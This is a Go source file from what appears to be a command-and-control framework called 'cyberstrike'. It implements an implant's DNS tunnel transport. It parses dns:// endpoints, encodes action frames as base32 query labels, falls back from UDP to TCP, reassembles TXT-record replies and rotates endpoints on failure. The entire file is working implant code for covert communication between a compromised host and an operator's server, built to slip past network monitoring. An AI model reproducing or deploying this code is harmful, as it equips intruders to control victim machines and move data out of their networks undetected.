package main

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/cyberstrike/cyberstrike/internal/dnstunnel"
)

const (
	dnsQueryTimeout = 5 * time.Second
	dnsMaxPacket    = 4096
	dnsMaxChunks    = 4096
)

var errDNSTruncated = errors.New("implant: dns response truncated")

type dnsEndpoint struct {
	addr     string
	suffix   string
	forceTCP bool
}

// parseDNSEndpoint parses dns://host:port[/suffix][?suffix=domain&tcp=1].
// The port defaults to 53 when omitted, and the URL path (or suffix query
// parameter) is the domain suffix appended to generated QNAMEs.
func parseDNSEndpoint(raw string) (dnsEndpoint, error) {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return dnsEndpoint{}, fmt.Errorf("implant: dns endpoint parse: %w", err)
	}
	if !strings.EqualFold(u.Scheme, "dns") || u.Host == "" || u.Hostname() == "" {
		return dnsEndpoint{}, fmt.Errorf("implant: dns endpoint must look like dns://host:port[/suffix] (got %q)", raw)
	}
	addr := u.Host
	if _, _, splitErr := net.SplitHostPort(addr); splitErr != nil {
		addr = net.JoinHostPort(u.Hostname(), "53")
	}
	suffix := dnstunnel.ParseSuffixFromURLPath(u.Path)
	q := u.Query()
	if s := strings.TrimSpace(q.Get("suffix")); s != "" {
		suffix = s
	}
	suffix, err = dnstunnel.NormalizeSuffix(suffix)
	if err != nil {
		return dnsEndpoint{}, fmt.Errorf("implant: dns suffix: %w", err)
	}
	tcpParam := strings.ToLower(strings.TrimSpace(q.Get("tcp")))
	return dnsEndpoint{
		addr: addr, suffix: suffix,
		forceTCP: tcpParam == "1" || tcpParam == "true" || tcpParam == "yes",
	}, nil
}

// postDNS carries one action frame over the DNS TXT tunnel carrier (UDP with
// automatic TCP fallback on truncation or transport failure). Request chunks
// travel as base32 QNAME labels, reply chunks are fetched sequentially from
// TXT records when a response exceeds one chunk.
func (c *implantClient) postDNS(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	cfg, err := parseDNSEndpoint(ep.URL)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	frame := buildCarrierActionFrame(body, transportID)
	chunks := dnstunnel.SplitChunks(frame, dnstunnel.MaxQueryChunkBytes)
	if len(chunks) == 0 || len(chunks) > dnsMaxChunks {
		return nil, 0, fmt.Errorf("implant: dns frame needs %d chunks (limit %d)", len(chunks), dnsMaxChunks)
	}
	var udpErr error
	if !cfg.forceTCP && !c.dnsTCPPreferred {
		reply, err := c.dnsExchangeAll(ctx, cfg, chunks, false)
		if err == nil {
			return c.handleDNSGatewayReply(reply)
		}
		udpErr = err
		if !errors.Is(err, errDNSTruncated) && ctx.Err() != nil {
			return nil, 0, ctx.Err()
		}
	}
	reply, err := c.dnsExchangeAll(ctx, cfg, chunks, true)
	if err != nil {
		c.rotateEndpoint()
		if udpErr != nil && !errors.Is(udpErr, errDNSTruncated) {
			return nil, 0, fmt.Errorf("implant: dns udp: %v; tcp: %w", udpErr, err)
		}
		return nil, 0, fmt.Errorf("implant: dns: %w", err)
	}
	return c.handleDNSGatewayReply(reply)
}

func (c *implantClient) handleDNSGatewayReply(reply []byte) ([]byte, int, error) {
	out, status, errMsg, derr := decodeWSGatewayReply(reply)
	if derr != nil {
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: dns reply: %w", derr)
	}
	if status != http.StatusOK {
		return []byte(errMsg), status, nil
	}
	return out, http.StatusOK, nil
}

func newDNSMid() (uint16, error) {
	var b [2]byte
	if _, err := rand.Read(b[:]); err != nil {
		return 0, err
	}
	mid := binary.BigEndian.Uint16(b[:])
	if mid == 0 {
		mid = 1
	}
	return mid, nil
}

func (c *implantClient) dnsExchangeAll(ctx context.Context, cfg dnsEndpoint, chunks [][]byte, useTCP bool) ([]byte, error) {
	mid, err := newDNSMid()
	if err != nil {
		return nil, err
	}
	total := uint16(len(chunks))
	var final dnstunnel.Reply
	for i, chunk := range chunks {
		query, err := dnstunnel.BuildQuery(mid, uint16(i), total, false, chunk, cfg.suffix)
		if err != nil {
			return nil, err
		}
		reply, err := c.dnsExchange(ctx, cfg.addr, query, useTCP)
		if err != nil {
			return nil, err
		}
		if reply.ID != binary.BigEndian.Uint16(query[0:2]) {
			return nil, errors.New("implant: dns transaction id mismatch")
		}
		if reply.Truncated {
			if !useTCP {
				return nil, errDNSTruncated
			}
			return nil, errors.New("implant: dns tcp reply truncated")
		}
		if i < len(chunks)-1 {
			if !reply.Ack {
				return nil, fmt.Errorf("implant: dns expected ack for chunk %d", i)
			}
			continue
		}
		if reply.Mid != mid {
			return nil, errors.New("implant: dns message id mismatch")
		}
		if reply.Ack {
			return nil, errors.New("implant: dns missing final reply")
		}
		if reply.Status != 0 {
			return nil, fmt.Errorf("implant: dns tunnel error: %s", strings.TrimSpace(string(reply.Chunk)))
		}
		if reply.Total == 0 || reply.Seq != 0 {
			return nil, errors.New("implant: dns invalid final reply header")
		}
		final = reply
	}
	if final.Total == 0 {
		return nil, errors.New("implant: dns empty reply")
	}
	out := append([]byte(nil), final.Chunk...)
	for seq := uint16(1); seq < final.Total; seq++ {
		query, err := dnstunnel.BuildQuery(mid, seq, 0, true, nil, cfg.suffix)
		if err != nil {
			return nil, err
		}
		reply, err := c.dnsExchange(ctx, cfg.addr, query, useTCP)
		if err != nil {
			return nil, err
		}
		if reply.ID != binary.BigEndian.Uint16(query[0:2]) {
			return nil, errors.New("implant: dns fetch transaction id mismatch")
		}
		if reply.Truncated {
			if !useTCP {
				return nil, errDNSTruncated
			}
			return nil, errors.New("implant: dns fetch reply truncated")
		}
		if reply.Mid != mid || reply.Total != final.Total || reply.Seq != seq {
			return nil, fmt.Errorf("implant: dns fetch header mismatch seq=%d", seq)
		}
		if reply.Status != 0 {
			return nil, fmt.Errorf("implant: dns fetch error: %s", strings.TrimSpace(string(reply.Chunk)))
		}
		out = append(out, reply.Chunk...)
	}
	return out, nil
}

func (c *implantClient) dnsExchange(ctx context.Context, addr string, query []byte, useTCP bool) (dnstunnel.Reply, error) {
	qctx, cancel := context.WithTimeout(ctx, dnsQueryTimeout)
	defer cancel()
	if useTCP {
		dialFn := c.dialContext
		if dialFn == nil {
			dialFn = defaultDialContext
		}
		conn, err := dialFn(qctx, "tcp", addr)
		if err != nil {
			return dnstunnel.Reply{}, fmt.Errorf("dns tcp dial %s: %w", addr, err)
		}
		defer conn.Close()
		if deadline, ok := qctx.Deadline(); ok {
			_ = conn.SetDeadline(deadline)
		}
		if len(query) > 0xFFFF {
			return dnstunnel.Reply{}, dnstunnel.ErrTooLarge
		}
		var hdr [2]byte
		binary.BigEndian.PutUint16(hdr[:], uint16(len(query)))
		if _, err := conn.Write(append(hdr[:], query...)); err != nil {
			return dnstunnel.Reply{}, fmt.Errorf("dns tcp write: %w", err)
		}
		if _, err := io.ReadFull(conn, hdr[:]); err != nil {
			return dnstunnel.Reply{}, fmt.Errorf("dns tcp read length: %w", err)
		}
		n := int(binary.BigEndian.Uint16(hdr[:]))
		if n < 12 || n > dnsMaxPacket*2 {
			return dnstunnel.Reply{}, fmt.Errorf("dns tcp response length %d out of range", n)
		}
		buf := make([]byte, n)
		if _, err := io.ReadFull(conn, buf); err != nil {
			return dnstunnel.Reply{}, fmt.Errorf("dns tcp read response: %w", err)
		}
		return dnstunnel.DecodeResponse(buf)
	}
	// Direct UDP (proxied builds prefer TCP above because HTTP CONNECT and
	// SOCKS5 proxies only carry TCP streams).
	d := &net.Dialer{Timeout: 5 * time.Second}
	conn, err := d.DialContext(qctx, "udp", addr)
	if err != nil {
		return dnstunnel.Reply{}, fmt.Errorf("dns udp dial %s: %w", addr, err)
	}
	defer conn.Close()
	if deadline, ok := qctx.Deadline(); ok {
		_ = conn.SetDeadline(deadline)
	}
	if _, err := conn.Write(query); err != nil {
		return dnstunnel.Reply{}, fmt.Errorf("dns udp write: %w", err)
	}
	buf := make([]byte, dnsMaxPacket)
	n, err := conn.Read(buf)
	if err != nil {
		return dnstunnel.Reply{}, fmt.Errorf("dns udp read: %w", err)
	}
	return dnstunnel.DecodeResponse(buf[:n])
}
